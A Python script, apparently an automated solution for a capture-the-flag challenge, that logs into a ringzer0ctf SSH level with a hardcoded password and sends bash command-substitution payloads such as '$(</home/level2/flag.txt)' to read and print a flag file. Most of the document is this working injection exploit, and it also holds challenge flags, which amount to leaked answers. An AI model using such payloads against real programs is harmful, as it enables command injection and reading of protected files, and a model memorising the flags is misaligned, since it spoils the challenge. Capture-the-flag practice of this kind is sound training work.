#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10219
USER = "level2"
PASSWORD = "FLAG-U96l4k6m72a051GgE5EN0rA85499172K"


def recv_until(chan, needle=None, seconds=5.0):
    end = time.time() + seconds
    chunks = []
    text = ""
    while time.time() < end:
        while chan.recv_ready():
            part = chan.recv(8192).decode("utf-8", "replace")
            chunks.append(part)
            text += part
            if needle and needle in text:
                return "".join(chunks)
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    payloads = [
        "x$(</home/level2/flag.txt)",
        "$(</home/level2/flag.txt)",
        "${PATH:0:0}$(</home/level2/flag.txt)",
    ]
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=160, height=50)
    transcript = [f"NONCE={nonce}\n", recv_until(chan, "Your input:", 5.0)]
    for payload in payloads:
        chan.send(payload + "\n")
        transcript.append(f"\n$ {payload}\n")
        out = recv_until(chan, "Your input:", 4.0)
        transcript.append(out)
        if "FLAG-" in out:
            break
    chan.close()
    client.close()
    text = "".join(transcript)
    sys.stdout.write(text)
    match = re.search(r"FLAG-[0-9A-Za-z]+", text)
    if not match:
        return 1
    print(f"FLAG={match.group(0)}")
    print(f"NONCE_ECHO={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
